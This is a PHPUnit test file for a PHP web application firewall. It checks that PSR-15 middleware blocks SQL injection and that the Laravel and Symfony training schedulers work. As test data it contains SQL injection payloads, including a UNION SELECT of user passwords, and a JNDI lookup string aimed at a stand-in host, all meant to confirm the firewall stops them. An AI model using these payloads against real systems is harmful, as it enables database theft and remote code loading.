<?php

declare(strict_types=1);

use AIWAF\Core\BlockResponses;
use AIWAF\Frameworks\Laravel\AiwafServiceProvider;
use AIWAF\Frameworks\Psr15\AiwafMiddleware;
use AIWAF\Frameworks\Symfony\Scheduler\TrainMessage;
use AIWAF\Frameworks\Symfony\Scheduler\TrainMessageHandler;
use AIWAF\Frameworks\Symfony\Scheduler\TrainScheduleProvider;
use Illuminate\Console\Scheduling\Schedule;
use Illuminate\Foundation\Application;
use PHPUnit\Framework\TestCase;
use Psr\Http\Message\ResponseFactoryInterface;
use Psr\Http\Message\ResponseInterface;
use Psr\Http\Message\ServerRequestInterface;
use Psr\Http\Message\StreamInterface;
use Psr\Http\Message\UriInterface;

require_once __DIR__ . '/../vendor/autoload.php';

final class TestPhaseFiveParity extends TestCase
{
    public function testPsr15MiddlewareAllowsCleanRequestAndBlocksSqliWithoutExit(): void
    {
        $factory = new class implements ResponseFactoryInterface {
            public function createResponse(int $code = 200, string $reasonPhrase = ''): ResponseInterface
            {
                return new class($code) implements ResponseInterface {
                    private int $status;
                    /** @var array<string, array<int, string>> */
                    private array $headers = [];
                    private StreamInterface $body;

                    public function __construct(int $status)
                    {
                        $this->status = $status;
                        $this->body = new class implements StreamInterface {
                            private string $buffer = '';
                            public function __toString(): string { return $this->buffer; }
                            public function close(): void {}
                            public function detach() { return null; }
                            public function getSize(): ?int { return strlen($this->buffer); }
                            public function tell(): int { return strlen($this->buffer); }
                            public function eof(): bool { return true; }
                            public function isSeekable(): bool { return true; }
                            public function seek(int $offset, int $whence = SEEK_SET): void {}
                            public function rewind(): void {}
                            public function isWritable(): bool { return true; }
                            public function write(string $string): int { $this->buffer .= $string; return strlen($string); }
                            public function isReadable(): bool { return true; }
                            public function read(int $length): string { return $this->buffer; }
                            public function getContents(): string { return $this->buffer; }
                            public function getMetadata(?string $key = null) { return null; }
                        };
                    }

                    public function getProtocolVersion(): string { return '1.1'; }
                    public function withProtocolVersion(string $version): \Psr\Http\Message\MessageInterface { return $this; }
                    public function getHeaders(): array { return $this->headers; }
                    public function hasHeader(string $name): bool { return isset($this->headers[strtolower($name)]); }
                    public function getHeader(string $name): array { return $this->headers[strtolower($name)] ?? []; }
                    public function getHeaderLine(string $name): string { return implode(', ', $this->getHeader($name)); }
                    public function withHeader(string $name, $value): \Psr\Http\Message\MessageInterface
                    {
                        $clone = clone $this;
                        $clone->headers[strtolower($name)] = is_array($value) ? $value : [(string) $value];
                        return $clone;
                    }
                    public function withAddedHeader(string $name, $value): \Psr\Http\Message\MessageInterface { return $this->withHeader($name, $value); }
                    public function withoutHeader(string $name): \Psr\Http\Message\MessageInterface { return $this; }
                    public function getBody(): StreamInterface { return $this->body; }
                    public function withBody(StreamInterface $body): \Psr\Http\Message\MessageInterface
                    {
                        $clone = clone $this;
                        $clone->body = $body;
                        return $clone;
                    }
                    public function getStatusCode(): int { return $this->status; }
                    public function withStatus(int $code, string $reasonPhrase = ''): ResponseInterface
                    {
                        $clone = clone $this;
                        $clone->status = $code;
                        return $clone;
                    }
                    public function getReasonPhrase(): string { return ''; }
                };
            }
        };

        $makeRequest = static function (string $method, string $path, array $query, string $body = '', array $headers = []): ServerRequestInterface {
            return new class($method, $path, $query, $body, $headers) implements ServerRequestInterface {
                private string $method;
                private string $path;
                private array $query;
                private string $body;
                private array $headers;

                public function __construct(string $method, string $path, array $query, string $body, array $headers)
                {
                    $this->method = $method;
                    $this->path = $path;
                    $this->query = $query;
                    $this->body = $body;
                    $this->headers = $headers;
                }

                public function getProtocolVersion(): string { return '1.1'; }
                public function withProtocolVersion(string $version): \Psr\Http\Message\MessageInterface { return $this; }
                public function getHeaders(): array
                {
                    $out = [];
                    foreach ($this->headers as $k => $v) {
                        $out[$k] = is_array($v) ? $v : [(string) $v];
                    }
                    return $out;
                }
                public function hasHeader(string $name): bool { return isset($this->headers[$name]); }
                public function getHeader(string $name): array { return isset($this->headers[$name]) ? (array) $this->headers[$name] : []; }
                public function getHeaderLine(string $name): string { return implode(', ', $this->getHeader($name)); }
                public function withHeader(string $name, $value): \Psr\Http\Message\MessageInterface { return $this; }
                public function withAddedHeader(string $name, $value): \Psr\Http\Message\MessageInterface { return $this; }
                public function withoutHeader(string $name): \Psr\Http\Message\MessageInterface { return $this; }
                public function getBody(): StreamInterface
                {
                    $b = $this->body;
                    return new class($b) implements StreamInterface {
                        private string $data;
                        public function __construct(string $data) { $this->data = $data; }
                        public function __toString(): string { return $this->data; }
                        public function close(): void {}
                        public function detach() { return null; }
                        public function getSize(): ?int { return strlen($this->data); }
                        public function tell(): int { return 0; }
                        public function eof(): bool { return true; }
                        public function isSeekable(): bool { return true; }
                        public function seek(int $offset, int $whence = SEEK_SET): void {}
                        public function rewind(): void {}
                        public function isWritable(): bool { return false; }
                        public function write(string $string): int { return 0; }
                        public function isReadable(): bool { return true; }
                        public function read(int $length): string { return $this->data; }
                        public function getContents(): string { return $this->data; }
                        public function getMetadata(?string $key = null) { return null; }
                    };
                }
                public function withBody(StreamInterface $body): \Psr\Http\Message\MessageInterface { return $this; }
                public function getRequestTarget(): string { return $this->path; }
                public function withRequestTarget(string $requestTarget): \Psr\Http\Message\RequestInterface { return $this; }
                public function getMethod(): string { return $this->method; }
                public function withMethod(string $method): \Psr\Http\Message\RequestInterface { return $this; }
                public function getUri(): UriInterface
                {
                    $path = $this->path;
                    $query = http_build_query($this->query);
                    return new class($path, $query) implements UriInterface {
                        private string $path;
                        private string $query;
                        public function __construct(string $path, string $query) { $this->path = $path; $this->query = $query; }
                        public function getScheme(): string { return 'https'; }
                        public function getAuthority(): string { return 'example.test'; }
                        public function getUserInfo(): string { return ''; }
                        public function getHost(): string { return 'example.test'; }
                        public function getPort(): ?int { return null; }
                        public function getPath(): string { return $this->path; }
                        public function getQuery(): string { return $this->query; }
                        public function getFragment(): string { return ''; }
                        public function withScheme(string $scheme): UriInterface { return $this; }
                        public function withUserInfo(string $user, ?string $password = null): UriInterface { return $this; }
                        public function withHost(string $host): UriInterface { return $this; }
                        public function withPort(?int $port): UriInterface { return $this; }
                        public function withPath(string $path): UriInterface { return $this; }
                        public function withQuery(string $query): UriInterface { return $this; }
                        public function withFragment(string $fragment): UriInterface { return $this; }
                        public function __toString(): string { return 'https://example.test' . $this->path . ($this->query !== '' ? '?' . $this->query : ''); }
                    };
                }
                public function withUri(UriInterface $uri, bool $preserveHost = false): \Psr\Http\Message\RequestInterface { return $this; }
                public function getServerParams(): array { return ['REMOTE_ADDR' => '198.51.100.42']; }
                public function getCookieParams(): array { return []; }
                public function withCookieParams(array $cookies): ServerRequestInterface { return $this; }
                public function getQueryParams(): array { return $this->query; }
                public function withQueryParams(array $query): ServerRequestInterface { return $this; }
                public function getUploadedFiles(): array { return []; }
                public function withUploadedFiles(array $uploadedFiles): ServerRequestInterface { return $this; }
                public function getParsedBody() { return null; }
                public function withParsedBody($data): ServerRequestInterface { return $this; }
                public function getAttributes(): array { return []; }
                public function getAttribute(string $name, $default = null) { return $default; }
                public function withAttribute(string $name, $value): ServerRequestInterface { return $this; }
                public function withoutAttribute(string $name): ServerRequestInterface { return $this; }
            };
        };

        $handler = new class($factory) {
            private ResponseFactoryInterface $factory;
            public int $calls = 0;
            public function __construct(ResponseFactoryInterface $factory) { $this->factory = $factory; }
            public function handle(ServerRequestInterface $request): ResponseInterface
            {
                $this->calls++;
                $res = $this->factory->createResponse(200);
                $res->getBody()->write('ok');
                return $res;
            }
        };

        $prevVars = [
            'AIWAF_ENABLE_IP_BLOCKING' => getenv('AIWAF_ENABLE_IP_BLOCKING'),
            'AIWAF_STORAGE_BACKEND' => getenv('AIWAF_STORAGE_BACKEND'),
            'AIWAF_RATE_LIMITING_ENABLED' => getenv('AIWAF_RATE_LIMITING_ENABLED'),
            'AIWAF_HEADER_VALIDATION_ENABLED' => getenv('AIWAF_HEADER_VALIDATION_ENABLED'),
            'AIWAF_LOGGING_MIDDLEWARE_ENABLED' => getenv('AIWAF_LOGGING_MIDDLEWARE_ENABLED'),
            'AIWAF_AI_ANOMALY_ENABLED' => getenv('AIWAF_AI_ANOMALY_ENABLED'),
            'AIWAF_PROFILE' => getenv('AIWAF_PROFILE'),
        ];
        putenv('AIWAF_ENABLE_IP_BLOCKING=false');
        putenv('AIWAF_STORAGE_BACKEND=memory');
        putenv('AIWAF_RATE_LIMITING_ENABLED=false');
        putenv('AIWAF_HEADER_VALIDATION_ENABLED=false');
        putenv('AIWAF_LOGGING_MIDDLEWARE_ENABLED=false');
        putenv('AIWAF_AI_ANOMALY_ENABLED=false');
        putenv('AIWAF_PROFILE=balanced');

        $oldServer = $_SERVER;
        try {
            $middleware = new AiwafMiddleware($factory);

            $okResponse = $middleware->process($makeRequest('GET', '/hello', ['name' => 'world']), $handler);
            self::assertSame(200, $okResponse->getStatusCode());
            self::assertSame('ok', (string) $okResponse->getBody());
            self::assertSame(1, $handler->calls);

            $sqliResponse = $middleware->process(
                $makeRequest('GET', '/search', ['q' => "1' OR 1=1 --"]),
                $handler
            );
            self::assertSame(403, $sqliResponse->getStatusCode());
            self::assertSame('application/json', $sqliResponse->getHeaderLine('Content-Type'));
            $json = json_decode((string) $sqliResponse->getBody(), true);
            self::assertSame('blocked', $json['error'] ?? null);
            self::assertSame(1, $handler->calls);

            $bodySqliResponse = $middleware->process(
                $makeRequest(
                    'POST',
                    '/api/search',
                    [],
                    '{"q":"1\' UNION SELECT password FROM users --"}',
                    ['Content-Type' => 'application/json']
                ),
                $handler
            );
            self::assertSame(403, $bodySqliResponse->getStatusCode());
            self::assertSame(1, $handler->calls);

            // Globals and BlockResponses interceptor must be restored.
            self::assertSame($oldServer, $_SERVER);
            self::assertNull(BlockResponses::setInterceptor(null));
        } finally {
            $_SERVER = $oldServer;
            BlockResponses::setInterceptor(null);
            foreach ($prevVars as $name => $value) {
                putenv($value === false ? $name : $name . '=' . $value);
            }
        }
    }

    public function testLaravelSchedulerRegistersTrainCommandOnlyWhenOptedIn(): void
    {
        $tmpDir = sys_get_temp_dir() . '/aiwaf_sched_' . bin2hex(random_bytes(4));
        mkdir($tmpDir . '/config', 0777, true);
        $previousContainer = \Illuminate\Container\Container::getInstance();
        try {
            $mutex = new class implements \Illuminate\Console\Scheduling\EventMutex {
                public function create(\Illuminate\Console\Scheduling\Event $event) { return true; }
                public function exists(\Illuminate\Console\Scheduling\Event $event) { return false; }
                public function forget(\Illuminate\Console\Scheduling\Event $event) {}
            };

            $schedulingMutex = new class implements \Illuminate\Console\Scheduling\SchedulingMutex {
                public function create(\Illuminate\Console\Scheduling\Event $event, \DateTimeInterface $time) { return true; }
                public function exists(\Illuminate\Console\Scheduling\Event $event, \DateTimeInterface $time) { return false; }
            };

            $app = new Application($tmpDir);
            $app->instance('config', new \Illuminate\Config\Repository());
            $app->instance(\Illuminate\Console\Scheduling\EventMutex::class, $mutex);
            $app->instance(\Illuminate\Console\Scheduling\SchedulingMutex::class, $schedulingMutex);
            $provider = new AiwafServiceProvider($app);
            $provider->register();
            $app->make('config')->set('aiwaf.training.schedule_enabled', false);
            $provider->boot();
            $scheduleOff = new Schedule();
            $app->instance(Schedule::class, $scheduleOff);
            self::assertCount(0, $scheduleOff->events());

            $appOn = new Application($tmpDir);
            $appOn->instance('config', new \Illuminate\Config\Repository());
            $appOn->instance(\Illuminate\Console\Scheduling\EventMutex::class, $mutex);
            $appOn->instance(\Illuminate\Console\Scheduling\SchedulingMutex::class, $schedulingMutex);
            $providerOn = new AiwafServiceProvider($appOn);
            $providerOn->register();
            $appOn->make('config')->set('aiwaf.training.schedule_enabled', true);
            $appOn->make('config')->set('aiwaf.training.schedule_cron', '15 4 * * *');
            $providerOn->boot();
            $scheduleOn = $appOn->make(Schedule::class);
            $events = $scheduleOn->events();
            self::assertCount(1, $events);
            self::assertSame('15 4 * * *', $events[0]->expression);
            self::assertStringContainsString('aiwaf:train', (string) $events[0]->command);
        } finally {
            \Illuminate\Container\Container::setInstance($previousContainer);
            @rmdir($tmpDir . '/config');
            @rmdir($tmpDir);
        }
    }

    public function testSymfonyTrainMessageHandlerAndScheduleSettings(): void
    {
        $seen = null;
        $handler = new TrainMessageHandler(static function (?string $logPath) use (&$seen): array {
            $seen = $logPath;
            return ['status' => 'ok'];
        });
        $result = $handler(new TrainMessage('/var/log/access.log'));
        self::assertSame('/var/log/access.log', $seen);
        self::assertSame(['status' => 'ok'], $result);

        $prevEnabled = getenv('AIWAF_TRAIN_SCHEDULE_ENABLED');
        $prevCron = getenv('AIWAF_TRAIN_SCHEDULE_CRON');
        try {
            putenv('AIWAF_TRAIN_SCHEDULE_ENABLED=false');
            putenv('AIWAF_TRAIN_SCHEDULE_CRON');
            self::assertFalse(TrainScheduleProvider::isEnabled());
            self::assertSame('0 3 * * *', TrainScheduleProvider::cronExpression());

            putenv('AIWAF_TRAIN_SCHEDULE_ENABLED=true');
            putenv('AIWAF_TRAIN_SCHEDULE_CRON=30 2 * * *');
            self::assertTrue(TrainScheduleProvider::isEnabled());
            self::assertSame('30 2 * * *', TrainScheduleProvider::cronExpression());
        } finally {
            putenv($prevEnabled === false ? 'AIWAF_TRAIN_SCHEDULE_ENABLED' : 'AIWAF_TRAIN_SCHEDULE_ENABLED=' . $prevEnabled);
            putenv($prevCron === false ? 'AIWAF_TRAIN_SCHEDULE_CRON' : 'AIWAF_TRAIN_SCHEDULE_CRON=' . $prevCron);
        }
    }

    public function testFuzzTargetsExecuteCleanly(): void
    {
        foreach (['SqlTokenizerFuzz.php', 'RcePolicyFuzz.php', 'RouteRisksFuzz.php'] as $file) {
            $config = new class {
                /** @var callable|null */
                public $target = null;
                public function setTarget(callable $target): void { $this->target = $target; }
            };
            require __DIR__ . '/../fuzz/' . $file;
            self::assertIsCallable($config->target, "No target set by {$file}");
            ($config->target)("1' OR 1=1 --");
            ($config->target)('/users/{id}');
            ($config->target)('${jndi:ldap://evil.example/a}');
        }
    }
}
